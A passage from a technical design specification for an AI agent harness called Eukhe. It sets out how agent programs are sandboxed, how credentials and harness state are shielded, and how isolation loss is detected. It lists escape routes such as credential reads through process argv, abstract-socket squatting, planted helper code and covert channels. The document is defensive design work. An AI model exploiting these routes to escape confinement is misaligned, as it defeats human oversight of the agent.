counted (tm8, sr113), else refused naming the grant needed and the platform fact, whatever the run's kind except an external tool run, which is always refused (§7); signal and abstract-socket scope are platform facts handled by C15, not profile parts.|ds10, df9, sr161, sr54|
|C11|The policy and the state protect themselves. While isolation holds, nothing an agent does and nothing a program it runs does changes the store or any other state part: no effect, message, daemon or CLI command, file write, rename, link, change of mode, owner, times or extended attributes (of a state part or a directory on a path to one), socket connection, signal, or change of an Eukhe process's limits or scheduling. Provider CLIs, credential helpers, an agent's file tools and the external tools Eukhe needs act only as program runs (§1), so this holds for them through their profiles; only Eukhe's own processes and its launcher act outside every profile. A write to the store's files asks a user whatever the set holds. The project's `.eukhe/` is not state: its keys apply only at a digest the principal accepted (§4).|df9, T11|
|C15|Isolation is a fact per position. Every program run shares the user's OS identity; it breaks isolation only when it is not confined, or confined yet able to reach Eukhe's state (sr179 as reworded, decision 1). A run is isolated up to the first of: an `Unconfined` program run (an in-process host tool call that executes agent-supplied content or declares nothing counts as one, C23); a confined run on a platform where signals or sockets of Eukhe are reachable (§5, tier L3); a confined run with a direct `AnyNet`, or with a `Send` grant naming an address of this machine (C22), on any platform (it reaches every loopback service and every address of this machine, and some services there act with the user's access); a confined run under a mechanism version with a disclosed, unfixed instance on the escape list in force; a disclosure recorded while a program run under a version it leaves unfixed is live (at the disclosure's position); a program run started while a state file has more than one link (§4); on macOS, or on a Linux tier without user namespaces, a scan of §4 that finds the value of a credential Eukhe uses in the argv or environment of a process of the user that a confined program can read there (`kern.procargs2`; `/proc/<pid>/cmdline`), placing the loss at the start of the earliest program run live since the last scan that found none (§4); a loss of another run on the same account and machine (below). State is shared by every run on the account and machine, so a loss in one run is a loss, at its position, for every run live then and every run started after it, until the principal re-establishes isolation on the principal channel with an explicit command, recorded. Re-establishment: an unconfined program can have rewritten every file the user owns, Eukhe's executables, its stored digests, `PATH` directories and shell start-up files included, and patched a running Eukhe process, so the re-establishment trusts none of them. Every Eukhe process is stopped first; the comparison runs in a fresh process started from executables whose signer a verifier outside the user's write reach checks against the pinned release identity; where no such verifier exists (a user-owned install on Linux), the principal reinstalls Eukhe from a release they verify before re-establishing, and the report says the re-establishment rested on that reinstall. The guarantee rests on that launch: the pre-loss notice names the exact commands, by which the principal checks the binary by absolute path with an OS tool (on macOS `/usr/bin/codesign --verify` with a requirement naming Eukhe's Team ID, since a valid signature alone admits any signer; on Linux the root-owned verifier) and starts it by absolute path through `/usr/bin/env -i`, so no user `PATH` entry, alias or start-up file chooses the program; a re-establishment started otherwise is recorded as resting on the principal's launch, and the report says so. The digests of the state parts kept at the last isolated position are bound into the head digest delivered with the pre-loss notice, and the comparison uses them only after checking them against that head digest, which the principal confirms on the principal channel from the notice they received. Eukhe then compares every state part outside the anchored record (settings, agent profiles, cron jobs, credentials, path marks, ingested disclosures, the loss list, its executables, the auto-start locations, the credential-run files and software delegates of §4, the deny set's files) with those digests and shows the principal every difference, each of which the principal restores or accepts; it lists the user's processes and user service units (systemd user units, launchd agents) that do not descend from Eukhe; the principal states that no process an unconfined program run started survives, nor, on macOS, any process of a program run since the last re-establishment (§1), recorded as the principal's statement on every platform; Eukhe sets each path's mark to the highest of its mark at the last isolated position and the marks confined runs gave it since, which drops the highest mark `Unconfined` runs set (decision 13). An unconfined program can have copied state content into a path whose mark this lowers, so Eukhe marks every credential it held during the loss as exposed (C18's "credentials exposed", with a notice on the principal channel once per session) until the principal states its rotation, recorded, or its value changes, and ends the hold of every held-out content that existed during the loss: its contract's judgings report that content as visible to the worker (sr91) until the principal replaces it, and its copy is no longer held-out content (§2, limits). Then Eukhe delivers a new anchor of the head digest. Before a loss, the harness delivers to the principal of every run it reaches, on the principal channel, stored out of agents' reach, the head digest and a notice naming the position (sr179); a loss placed by a disclosure cannot precede its ingestion, so that notice is delivered at ingestion, before the next decided effect, and the report says the notice followed the loss. From the loss on the run is not isolated, its facts are unprotected (sr91), and a software delegate's decision is judged from that notice (sr151).|sr179, sr91, sr151, sr98, df8|
|C16|Platforms without a mechanism. A platform that cannot enforce the profile reports so before the run; its program runs need `Unconfined`. The shipped interactive default holds `Unconfined` (sr51, sr73), and every agent of an interactive run holds it exactly when the root does (decision 9); no shipped default of a scheduled, loop or autoresearch run holds it (sr113, sr133), and no spawn passes it to an agent of such a run. A principal asks for confinement for an interactive run by starting it without `Unconfined`; then every program run of it that the platform cannot enforce, provider, credential and file-tool runs included, is refused with the reason (§7).|sr73, sr113, ds10|
|C17|Report facts (sr18). The record entry of each program run names its outcome, mechanism and version, profile digest, mark, whether it held the cache grant, and the digest of the escape list in force. The report states as witnessed facts: its issue date; the core builds, trusted base list versions and placements in force and when they changed; which mechanism and version each program ran under; for each escape-list instance whose fixed version the host meets, the probe result (C19); which model requests were unconfined; the count and causes of unconfined runs; the count of interactive confined runs whose write reach leaves the project scope (the temp dir, the POSIX shared memory and semaphore namespace, the cache trees, widened read trees), each counted as one irreversible effect (tm8, sr51); the program runs that held the cache grant and its trees; the files of each in-place write tree that had more than one link at a program run's start, with their counts, and that a run in a copy Eukhe makes avoids them (§4, aliases); the metadata changes a profile allowed as widened (§5); the deferred execution files the run wrote (§8); whether a breach was detected (§8); the escape list's digest and date, with a qualifier when it is older than the stated age; the position isolation was lost, if it was; and, when it relies on confinement, a reference to C25's figures for each mechanism used. Denials observed are reported as measured.|sr18, sr41, tm8|
|C18|Label. The label carries "unconfined" exactly when some program run of the run (check and proof runs and in-process host tool calls that count as program runs, C23, included) ended `Unconfined`, or ran while the escape list in force held a disclosed, unfixed instance for its mechanism version (a long-lived program counts from the disclosure on); it carries "not isolated" exactly when C15 places a loss; it carries "highest mark" exactly when some program run of the run held the highest mark through an `Unconfined` run's write reach (§1: it read such a path or channel, or was live when such a run raised it), with no re-establishment between that run and the raise (decision 13); it carries "credentials exposed since <time> (unconfined step); rotate them" exactly when the run used a credential that a re-establishment marked exposed and whose mark has not cleared (C15).|df8, sr80, sr119|
|C19|Escape list and disclosures. Each release ships an escape list: per mechanism, its escape classes, each with the date it was listed, and disclosed instances with, on each release branch (a macOS release line, a stable kernel series, a distribution's kernel package), the version that introduced them and the fixed version where one exists, and a probe. An escape class counts only if listed before any disclosure within it. A disclosed instance voids confinement, whether or not its class is listed, on every host that is not fixed for it and is either on a branch at or above its introducing version there or on a branch with no recorded introducing version (distribution kernels and macOS lines backport code, so a lower version number does not exclude it); a host is fixed for it only when its version is at or above its branch's fixed version and the instance's probe passes on that host; the probe of every instance runs on every host that has the mechanism, at session start and again when a disclosure is ingested, before the program run, and both facts are reported (decision 7); a host on a branch with no fix is unfixed unless it is on a branch whose recorded introducing version it is below. An instance the shipped profile blocks (a seccomp rule, a Seatbelt deny) is listed with that rule, and its probe runs against the shipped profile; it voids nothing while the probe passes. An instance with no probe yet leaves every host it may affect unfixed. A disclosure ingested on the account qualifies the label from that position on in every run live at it and every later run (§1, escape list in force). A disclosure after the report's date is appended as a relayed fact (source, date, content) with the witnessed fact of which mechanism versions the report's program runs used; no label changes.|sr119, df9|
|C20|Checks are confined to their copy. A check's command and a law check's proof run start under a profile that writes only inside the check's copy of the judged work state and its private temp dir (§5), with no shared temp, cache or per-user directory, no POSIX IPC, and no widened metadata change outside it, and sends nothing unless the check holds a send grant; a check that reads held-out content has `NoNet`, `NoBind` and no `Socket` grant whatever it holds, since an agent keeps what a caller stores for later callers (§1) and a server the check runs hands what it reads to whoever connects. The operating system writes crash and denial records outside every profile, with data the program chose (macOS ReportCrash to `~/Library/Logs/DiagnosticReports` and core files to `/cores`, and the unified log's Sandbox line for each denial, naming the denied path or service, to `/private/var/db/diagnostics`; a Linux `core_pattern` helper to `/var/crash`, the journal or the coredump store, or a core file at the path `core_pattern` names, relative to the crashing process's working directory when it is relative; the Linux kernel's message for a fatal signal no handler caught, with the process name, registers and code bytes, and Landlock's audit records, to the kernel ring buffer, the journal and `/var/log`): those stores are state no agent program reads, `syslog` is denied and no profile reaches `logd` or `diagnosticd` (§4, §5), and every program run and every Eukhe process starts with the hard `RLIMIT_CORE` at 0, so none writes a core file (§4, crash reports and system logs). It reads the closure parts and check tools its contract fixes by digest from their copies under `~/.eukhe` (§4); it reads any other path in the write reach of a program run on the account and machine since the contract fixed its digests (the write trees of those runs, the cache trees, and, after an `Unconfined` program run, every path the user can write; the persistent path marks of §1 record that reach) only as an input reported unprotected (tm4). Live program runs can pass data to each other through argv on Linux without a PID namespace and on macOS (§1) and through the covert channels of §2's limits, so on every platform a check that reads held-out content runs only while no other confined program on the account and machine is live: its start stops every live confined program on the account and machine, recorded and shown on the principal channel of each one's run (a long-lived program restarts after the judging), and none starts while it runs. On macOS, where a program run's end is not established (§1), that stop rests on the probe, so the report states that the held-out content was exposed to those live channels. The copy of a check that read held-out content is deleted when its judging ends, before any program of the worker starts. Reading a file sets its access time where the file system keeps access times (Linux `relatime`, the default), a lasting channel no write right governs: in tier N a held-out check reads outside its copy only through read-only binds, on which the kernel sets no access time; elsewhere it is a covert channel of §2's limits, and the report states that the held-out content was exposed to it. Judgings that run check code unconfined draw on their own irreversible allowance, a count and a value cap per run and per account, zero by default for non-interactive runs; the report states their effects are uncounted beyond that count (sr112). A recorded stop voids every grant to run check code unconfined: no such program starts after it, a running one is stopped, and the judging is undecided with cause "stopped".|tm4, sr112, sr172, sr136|
|C21|Long-lived programs. A kernel, MCP server, language server or file-tool run (§1) keeps the profile it started with and holds no cache grant (it reads the caches only), so a raised mark never stops it for the cache. A grant widened later reaches it only at a restart; a revocation that covers an effect its profile allows stops it before the next effect of the subtree is decided (C5). Its mark rises as §1 states; when its profile allows a direct send, `AnyBind` or, on macOS, a loopback bind with a ceiling below the raised mark, it is stopped before the run that raises the mark starts.|C5, C9, C7|
|C22|Network through the core. Every connection a confined program opens through the proxy is an effect submitted to the core: a send to the host at the program's current mark (C7, §1), metered or refused on a billing host (sr54), recorded with author and cause. The core decides the send on the name the program presents, before any lookup, and a refused name is never resolved, so no name a grant does not cover reaches a resolver. When the program's mark rises (§1), the proxy closes each connection it holds open for that program to a host whose grant's ceiling is below the raised mark, before the run that raised it starts, since it reads no content of a connection it relays once that connection is open. The exceptions are a connection to the host for which a program run's grant carries a secret (an MCP server's HTTP API, §4, credentials), where the proxy reads each request to add the secret as its `Authorization` header, and a provider run's connection to a provider host the release's per-CLI list names, where it reads each request and each token endpoint response to swap the run's placeholders and the real tokens (§1, provider run; §10); it closes those connections on a rise as well. The proxy then resolves an allowed name once and dials the checked address; unless a grant names the address, it refuses IP literals, every address assigned to an interface of this machine and every address inside an on-link prefix of those interfaces (both read at each dial, so a router or NAS on the local network's global IPv6 prefix is refused), and every address of a private or local network: 0.0.0.0/8, 127.0.0.0/8, 10.0.0.0/8, 100.64.0.0/10, 169.254.0.0/16, 172.16.0.0/12, 192.168.0.0/16, `::`, `::1`, fe80::/10, fc00::/7, and IPv4-mapped (`::ffff:0:0/96`) addresses and addresses under a NAT64 prefix (the well-known `64:ff9b::/96`, the local-use `64:ff9b:1::/48`, and every prefix the host has discovered, RFC 7050 or a router's PREF64 option) judged as the IPv4 address they embed. A `Send` grant carries no port, so one that names an address of this machine (0.0.0.0/8, 127.0.0.0/8, `::`, `::1`, an address of one of its interfaces, or one of those in an IPv4-mapped or NAT64 form) reaches every service listening there: a program run holding one counts as a confined run with a direct `AnyNet` for C15 (a loss) and for §1's loopback-server channel.|C7, sr54|
|C23|In-process placement. Every host tool or callback of the in-process placement declares whether it executes agent-supplied content; a call of one that does, or that declares nothing, runs that content under no mechanism, so it is an `Unconfined` program run for C9, C16, C18 and C24: it needs the `Unconfined` grant, counts under tm8, sets "unconfined", is refused in scheduled, loop and autoresearch runs, and makes the run not isolated (sr98, ds10). A program it starts through Eukhe's launcher is confined like any other.|sr98, sr19, ds10|
|C24|Non-interactive runs. Scheduled, loop and autoresearch runs write only to a harness-owned copy of the scope, which holds no state part (§4, copies), handed over at acceptance (the hand-over changes no state part, refusing and showing each such change, and shows every deny-set path it would change and every new file it would place in a `PATH` directory before it writes, §8), and to each program run's private temp dir, which lies in the work root (on macOS on the disk-image volume of §5) and no other program run reaches (§5) (the crash handler's reports aside, which no agent program reads, C20): their profiles write no shared temp, cache or per-user directory, change no metadata outside the copy (no widened change, §5) and reach no POSIX IPC (Xcode tool shims, which need the per-user directories, are narrowed there; the tool's real path works), and they hold no cache grant, so a tool that must write a cache uses one inside the copy, set through the tool's variable on the release's cache list. They run no unconfined program, and their report's first line says so (sr113); a model request to a provider that declares provider-side execution outside a listed mechanism is an unconfined program run and refused for them, the report's first line naming the grant needed. After an interactive unconfined step and before the next re-establishment, their programs read paths at the highest mark (decision 13), so their model requests above the contract's default mark are refused (sr51) and the report's first line names "highest mark" as the cause. For interactive runs the report's first line states that billed cost of unconfined program runs outside the core's rulings is unbounded.|sr73, sr113, sr51|
|C25|Measured. Per listed mechanism and release, Eukhe publishes, with method, sample and date: the escape rate red-teaming finds with the strongest available model, as a lower bound with recall on seeded known escapes; the time from disclosure to a fixed release; per law-check closure, the rate of proofs accepted for a term other than the delivered one; the bandwidth of each covert channel §2's limits list and the side-channel rate (neither is on the escape list, sr18); the denial rate and the start-up and run-time cost of confinement on recorded sessions.|sr41, sr96, sr136|

## 3. What exists in eukhe

- No mechanism. A search of `crates/`, `bend/` and `laws/` for landlock,
  seatbelt, sandbox-exec, bwrap and seccomp finds nothing.
- Program runs start with plain `tokio::process::Command` and a new process
  group: the `bash` tool's external commands
  (`crates/eukhe-shell/src/run.rs:901-913`), durable exec
  (`crates/eukhe-durable/src/env/native/exec.rs:129,518`), the Python kernel
  (`crates/eukhe-core/src/kernel/manager/startup.rs:324,380-397`), gate and
  check commands (`crates/eukhe-core/src/autonomous/gates.rs:412`); checks
  run "in the session cwd" (`durable/acceptance/evidence.rs:295`), not on a
  copy.
- The path policy (`crates/eukhe-core/src/durable/path_policy.rs:84-133`,
  `bend/path_policy.bend`) classes paths Secret, Protected, Inside, Outside
  on their real location; it is the base of the profile. The OS temp dir is
  a write root (`:121-131`) and holds the daemon socket
  (`$TMPDIR/eukhe-<uid>/daemon.sock`, `crates/eukhe-client/src/paths.rs:15-16`),
  so a write grant on the temp dir covers the socket today.
- `unsafe` is forbidden outside `crates/eukhe-bend/src/ffi.rs` (AGENTS.md),
  so no `pre_exec` hook can apply a policy after fork; a re-executed Eukhe
  binary applies it before `exec`, as `request_new_session` does for
  `setsid` (`crates/eukhe-types/src/platform/process.rs:55-60`).

## 4. State and how it leaves programs' reach

|Part|Location today|Rule|
|---|---|---|
|store, record, anchors, spend ledgers, settings, cron jobs, agent profiles|`~/.eukhe/` (`sessions/`, `config.cfg`, `settings.json`, `rlm-ledger/`, `cron-jobs.json`)|state tree: no content read, write, create, remove, rename or link, and no change of mode, owner, times or extended attributes|
|credentials|`~/.eukhe/auth.json`, `dashboard-token`; each provider CLI's config dir and the Keychain item that holds its token (credential state for every run, provider runs included; a provider run reads only its own config dir in the work root, §1) and AWS files when Eukhe uses them for a provider; a provider credential in the environment Eukhe starts with (`ANTHROPIC_API_KEY`, `AWS_SECRET_ACCESS_KEY`, the release's list); every secret Eukhe's settings hold for a program run (an MCP server's `env` or `args` value, such as a `GITHUB_TOKEN`); every file a credential run reads to produce a credential, and every socket of an agent it asks to decrypt or sign, named by the principal (third column)|state: no read, write, create, remove, rename or link, and no change of mode, owner, times or extended attributes, since a written provider configuration (an AWS `credential_process` line) makes Eukhe run a program of the agent's choosing as a credential run; the only exceptions are a provider run's reads and writes of its own config dir in the work root (which holds a placeholder, or the real token for a CLI the run report names as holding it, §1) and a credential run's reads of the files, and connections to the sockets, named for it (§1). A secret for a program run that serves an HTTP API never enters that run: the proxy adds it as the `Authorization` header of each request to the host the grant names. That needs the proxy to handle those requests' content (§10): the server either sends them to a plain-HTTP endpoint of its run's proxy, which makes the upstream TLS connection, or trusts a per-run certificate authority with which the proxy terminates TLS for that host (which form each server takes is on the release's per-server list; not measured). Only a server that needs the raw token (a non-HTTP protocol, or a server that takes neither form) gets it, as C9 states: never in argv, on macOS never in the environment, through a file in the run's private temp dir; a macOS server the principal allows to take it from its environment makes the scan below find it; each run report names every server that got a raw token (§2, limits). A program run that receives a raw token runs code that then holds it, so its files are held as a credential run's are (row below): its install tree, its interpreter, that interpreter's load directories and the environment a runner builds for it (`uvx`, `npx`) are state with no write; one with any of them in a cache tree is refused, its server reported unusable, and one with any of them in the write reach of any program run on the account and machine starts only after the principal accepts their digests, bound and checked before each start. A file outside `~/.eukhe` was in reach of programs before it became state, so when it becomes a credential, provider-configuration or delegate state part, Eukhe shows the principal on the principal channel every command it will run as a credential run and binds the confirmed digest; a provider whose file changed since that confirmation is refused. When a provider's credential comes from a credential helper (an AWS `credential_process`, an API-key helper), the principal names on the principal channel, when the helper is configured, every file the helper reads to produce the credential (a key file, a `pass` entry, a gpg-encrypted file), every agent it asks to decrypt or sign (a gpg-agent, an ssh-agent, a desktop password manager's agent) and every vault host it sends to; those files and every socket of those agents, a gpg-agent's restricted extra socket included, are credential state from then on, under the rule for paths that become state (below), so no `Socket` grant of another run reaches those agents (C9), and a helper configured without that list is refused, its provider reported unusable. Eukhe re-execs itself at start with every variable on the release's credential list removed, so no Eukhe process after that re-exec holds one in its exec-time environment. The first image holds the environment it was started with until the re-exec, and on macOS a confined program can read it there (`kern.procargs2`), so a start whose environment held a variable on that list counts as a scan that finds the value (below) when a confined program on the account and machine is live at that start. The principal's shell and its other processes can still hold the same value where a confined program reads it (macOS `kern.procargs2`, C9; argv in `/proc/<pid>/cmdline` on Linux tiers without user namespaces; in tier N each confined program has its own PID namespace and `/proc`, and nothing of the principal's processes is in reach). There Eukhe scans the argv and environment of the user's processes it can read, through that same interface, for the values of the credentials it uses: at each program run's start and end, and once a second while a confined program is live; a value found places a loss at the start of the earliest program run live since the last scan that found none (C15), and the report names that cause. The scan detects; it does not prevent, and a value that appears and disappears between two scans reaches every confined program live then, undetected (§2, limits). In tier N a credential file outside `~/.eukhe` is covered by covering its parent directory (`~/.aws`, narrowed), since a rename onto a file-level mount point on the host removes that mount in the namespace (mount_namespaces(7)) and a token refresh renames|
|daemon and worker sockets|`$TMPDIR/eukhe-<uid>/`|macOS: pathname sockets moved to `~/.eukhe/run/` (phase 0), denied by the profile. Linux: abstract sockets (decision 3), unreachable from confined programs (`unix_scoped`, §5). Landlock's abstract scope covers connect and send, not bind, and a process of any user on the host can bind or connect to an abstract name, so each daemon or worker start binds a fresh random name (128 bits) kept as file content under `~/.eukhe/run/` (phase 0). The name is not secret: without a network namespace `/proc/net/unix` lists every abstract name, so a program can bind a name a stopped daemon left free. What keeps a client from a squatter is the handshake: the daemon and workers serve only a peer of their own uid (`SO_PEERCRED`), and a client sends nothing before the server proves knowledge of a secret kept in that file, never trusting a pid, which can be reused. The uid check keeps other users out; confined programs of the same uid are kept out by the scope and the secret|
|snapshots, child copies, check copies|`~/.eukhe/workspaces/`, snapshot dirs|moved to one work root outside `~/.eukhe` and outside every tree a shipped profile writes, the temp dir included (phase 0). The whole work root is state, with only a run's own copy, its scope, allowed back; so a copy Eukhe creates after a long-lived program started is out of that program's reach. Every copy, snapshot, restore and hand-over gives each destination path at least the mark of its source path in the per-account path-mark store (§1), so a mark is not lost by copying. A copy creates every name as a file of its own: `clonefile` of a directory gives each name a new inode with one link, hard-linked names of the source included (measured, R§5.1), and `FICLONE` and a plain copy create each file anew without preserving links, so no file of a copy shares an inode with a name outside it. A copy, snapshot or child copy holds no state part: every path of its source that is a state part of another row of this table, or lies in one, each part taken at its real path (held-out content's source path, a credential or credential-run file, an auto-start location a dotfiles manager linked into the scope), is left out, and a directory above one is copied entry by entry rather than cloned whole. When a path becomes state while copies exist, Eukhe removes its counterpart from each of them before the part counts as state, and a program that could read that counterpart before counts as having read the path (held-out content: unprotected in the report). The one exception is a held-out check's own copy, into which Eukhe places the held-out content the check reads from its digest-named copy under `~/.eukhe`; C20 deletes that copy when the judging ends. A restore or hand-over writes, removes, renames or creates no state part of another row and no path inside one: a part left out of the copy counts as unchanged, and any other change there is refused and shown on the principal channel (§8)|
|check definitions and held-out content|contract paths (V5)|copied under `~/.eukhe` when the contract sets them, held-out content under names derived from its digest so that a file name carries none of it; the check runs from that copy. State for the worker's programs; read-only input for the check's own command. The source path of held-out content is state too (no read) for every agent program on the account from the moment a contract names it; a program that read it before then makes the held-out content unprotected in the report. Other copies of the same content can lie in the scope, where a worker reads them without touching the source path: a committed version in a repository's object store (`git show HEAD:tests/holdout/t.py`), a duplicate file. So when a contract names held-out content, and again before each judging, Eukhe searches the scope and every copy of it: every git directory there (found as §8 finds them), through the launcher (§1), for any version of a held-out path in its history (`git log --all --reflog` on that path) and for a blob whose id is that of a held-out file, and every file there for a held-out file's digest. A find makes the held-out content unprotected in the report, naming where it was found, until the principal replaces it. A copy the principal keeps outside the scope is held out only when the contract names it too, and each judging's report says that the search covered the scope and its copies only|
|check tools and law-check closure parts|the proof checker, axiom files and test runners a contract fixes by digest (df6)|copied under `~/.eukhe` when the contract fixes them and run from that copy; state for every agent program; compared at re-establishment (C15)|
|project policy|`<project>/.eukhe/`|not state: every key applies only while the directory's digest equals one the principal accepted; a changed digest drops the project settings until the principal accepts them again|
|Eukhe's executables and its launcher|the Eukhe binaries themselves (daemon, CLI, launcher), or the directory that holds them when it holds nothing else; never a shared directory such as `~/.cargo/bin`; the launcher is Eukhe's own binary, no helper from `PATH`|no write. In tier N without Landlock, a write tree that holds an Eukhe binary in a shared directory makes the platform unable to enforce the profile, since an upgrade's rename removes a file-level mount|
|auto-start locations|every file that software outside Eukhe runs or applies with the user's access and no principal command, on the release's list, seeded with: `~/Library/LaunchAgents`; the whole systemd user unit search path (`~/.config/systemd/user`, `~/.config/systemd/user.control`, `~/.local/share/systemd/user`, `$XDG_RUNTIME_DIR/systemd/`) and the user manager's environment (`~/.config/systemd/user.conf`, `~/.config/environment.d/`); `~/.config/autostart`; the D-Bus session service directories (`$XDG_DATA_HOME/dbus-1/services`, `$XDG_RUNTIME_DIR/dbus-1/services` and the `dbus-1/services` directory under each `$XDG_DATA_DIRS` entry the user can write, flatpak's `~/.local/share/flatpak/exports` included), whose `Exec=` line the session bus runs when any client asks for an unowned name; `~/.config/user-tmpfiles.d`, whose lines rewrite user files at login; the user's crontab and `at` spool (through `crontab` and `at`, setuid or daemon paths); on macOS `$DARWIN_USER_TEMP_DIR/xcrun_db`, the cache the Xcode shims follow|state: no write; they run code later with the user's full access, Eukhe's state included. Every confined program's environment sets `xcrun_db` to a file in its run's private temp dir (§5), so the shims it runs keep their cache there and never need the shared one|
|Eukhe's processes|supervisor, workers, tiny workers, dashboard|no signal, trace, or change of limits or scheduling; loopback services answer only to a token that is state. A browser surface (the dashboard) takes that token in a request header, never in a cookie, since browsers share cookies across the ports of one host, and it refuses every request whose `Origin` or `Sec-Fetch-Site` is not its own exact origin, so a page another loopback port serves cannot act on it. The page obtains the token by a single-use code in the address the principal opens, spent on first use and exchanged for the token, which the page holds in memory only, never in an address, browser storage or history, so no file of the browser profile holds a live token. Each loopback service holds its port, fixed and outside the ephemeral range, on both `127.0.0.1` and `::1` from before the first program run, and no profile allows binding those ports (§5), so no program squats the address a client resolves `localhost` to (macOS tries `::1` first) during a restart or on the other address|
|endpoints of the trusted base and delegates on this machine|every address of this machine and port that Eukhe, a credential run or a software delegate connects to or listens on: loopback, the unspecified address, every address of an interface of this machine, their IPv4-mapped and NAT64 forms, and every name that resolves to one of those (resolved at each connect, as in C22): a local model provider (Ollama on 11434, LM Studio, vLLM, a gateway such as LiteLLM reached at the machine's LAN or Tailscale name), an MCP server over HTTP, a delegate|no profile binds those ports on any address (§5). A port rule binds only an explicit bind: a bind to port 0, or a `listen` on an unbound socket, can be given any free port of the host's ephemeral range. So before each program start Eukhe reads that range (`net.inet.ip.portrange.first`/`last` on macOS, `ip_local_port_range` on Linux), and an endpoint whose port lies in it, like one whose port is not known before a program that could bind it runs (an OAuth redirect listener) and one whose name first resolves to an address of this machine after a live profile was built, is used only through a server that proves a secret or a TLS identity, or while no program holding `Serve{Loopback, c}` or `Serve{Any, c}` outside tier N is live|
|provider runs|each provider CLI Eukhe serves model calls through (§1): its install tree (the package root the release's per-CLI list names, or else the directory holding its real path, with everything under it), its interpreter, that interpreter's load directories, its config dir, and each run's own config dir in the work root|the CLI's config dir and Keychain item are credential state for every run (row above); the run's own config dir holds a fresh placeholder for each token, which the proxy replaces by the real token on that run's connections to the provider's hosts and puts back in place of each new token a token endpoint returns (§1, C22), or the real token for a CLI the release's per-CLI list marks as unable to work with a placeholder, named in each run report (§2, limits); the install tree, the interpreter and its load directories are state with no write, a CLI with any of them in a cache tree is refused, and one with any of them in the write reach of any program run on the account and machine runs only after the principal, shown those runs on the principal channel, accepts their digests, bound and checked before each start (a changed digest refuses the CLI until accepted again). The run's profile is §1's: reads of the install tree, the interpreter, the base profile's system paths and its own config dir; writes of that config dir only; sends to the provider's hosts only; no bind; no read of the project, its copies or the state; the prompt on stdin, and a CLI that takes a prompt only in argv is refused. Its reply returns to the agent's context, so the CLI's built-in tools, hooks, MCP servers, plugins, file mentions and command expansion in the prompt are off (the release's per-CLI list), and a probe on the host, prompts asking through each of those features for a canary file Eukhe placed in the run's config dir, must return nothing of it before the CLI is used and after each change of its digests. On macOS a CLI that holds the real token and that the per-CLI list marks as keeping it in the Keychain gets `mach-lookup` of securityd, a stated exposure (§1). A CLI that fails under the profile or fails the probe is reported unusable, and the provider's HTTP API through the daemon is the fallback; on a platform that cannot enforce the profile the run is `Unconfined` or refused (§7)|
|credential runs|each credential helper the principal configures (§1), with its files (its install tree: the package root the release's per-helper list names, or else the directory holding its real path, with everything under it; every file it sources, requires or links outside that tree, named by the release's list or by the principal when configuring it), the interpreter that runs it and the load directories that interpreter reads by itself|state: no write. Planted code inside a credential run sees the credential, so the helper's real path is resolved through the clean `PATH` (§1), a script runs through its interpreter with the isolation flags, a helper one of whose files, interpreter or remaining load directory lies in a cache tree is refused, and one with any of them in the write reach of any program run on the account and machine (the persistent path marks of §1 record that reach) is refused unless the principal, shown those runs on the principal channel, accepts the digests of every one of its files, its interpreter and every file under each remaining load directory; those digests are bound and checked before each start, and a changed one refuses the helper. The run's profile is §1's: reads of these files and of the files named for it (row credentials), connections to the agent sockets named for it, sends to the vault hosts named for it, no write but its private temp dir, and the value returned on a pipe, so auto-start and state writes are outside it. Its children can carry what it reads in their argv or environment, so on macOS and on Linux without a PID namespace it starts only while every other live confined program is paused, and no other program run starts until its last process has exited (§1). An abstract Unix endpoint of its agent is used on tiers without a network namespace only through a server that proves a secret, or while no confined program is live; otherwise it is refused|
|software delegates|a delegate's executables, configuration and sockets when it runs on the machine outside Eukhe's processes; a delegate inside Eukhe's processes or off the machine is covered by the rows above|state: no write and no connect; its processes as Eukhe's processes. An executable of the delegate that lies in the write reach of any program run on the account and machine is used only after the principal, shown those runs on the principal channel, accepts its digest; that digest is bound and checked before each start. A delegate endpoint on an abstract Unix name is used on tiers without a network namespace only through a server that proves a secret, or while no confined program is live; otherwise it is refused, since a program can bind a free abstract name (Landlock scopes connect, not bind)|
|crash reports and system logs|`~/Library/Logs/DiagnosticReports` and `/Library/Logs/DiagnosticReports` (macOS ReportCrash and resource-limit reports) and `/cores` (macOS `kern.corefile`, `/cores/core.%P` by default, measured); the macOS unified log store (`/private/var/db/diagnostics`, `/private/var/db/uuidtext`, owned `root:admin` and readable by the first account, an administrator) and `/var/log` on macOS, which receive among others the Sandbox line for each denial, naming the path or service the program chose; `/var/crash`, the coredump store (`/var/lib/systemd/coredump`) and the kernel log on Linux, which receives the kernel's own message for a fatal signal no handler caught (`show_unhandled_signals`, on by default: the process name, registers and the code bytes at the faulting address, whatever `RLIMIT_CORE` is) and Landlock's audit records of denials: the kernel ring buffer, every journal (`/var/log/journal`, `/run/log/journal`, user and system) and `/var/log` (`kern.log`, `syslog`, `messages`), which the distribution's first user often reads through the `adm` or `wheel` group|state: no read for every agent program, since the crash handler, the logging daemon and the kernel write them outside every profile with data the program chose (registers, argv, environment, core, code bytes, a process name set with `PR_SET_NAME`, a denied path or service name); no profile reaches `logd` or `diagnosticd` by `mach-lookup` (the default deny, stated), seccomp denies `syslog` on every Linux tier, and `/dev/kmsg` is outside §4's `/dev` list. A Linux `core_pattern` that names a file rather than a helper (the kernel's default, `core`) puts the core relative to the crashing process's working directory, a path no list can hold, so every program run and every Eukhe process starts with the hard `RLIMIT_CORE` at 0, which an exec keeps: none of them writes a core file on either platform, and a pattern that names a helper hands the core to one of the stores above (**narrowed**: `journalctl`, `dmesg`, `/var/log`, crash logs, and on macOS `log show` and `log stream` are unavailable to agent programs, and programs run under Eukhe leave no core file)|
|Eukhe's process control files (Linux)|`/proc/<pid>/` of each Eukhe process (`oom_score_adj` and other files the same user may write); the cgroup directories holding them (`cgroup.kill`, `cgroup.freeze`, `memory.max`)|state: no write. No write tree reaches `/proc` or `/sys`: the core refuses a write grant there and cuts both out of a wider one (`Write{/}`), so a program changes its own process settings only through system calls (narrowed). An agent's file tools act only through its file-tool run (§1), under this rule like any program|
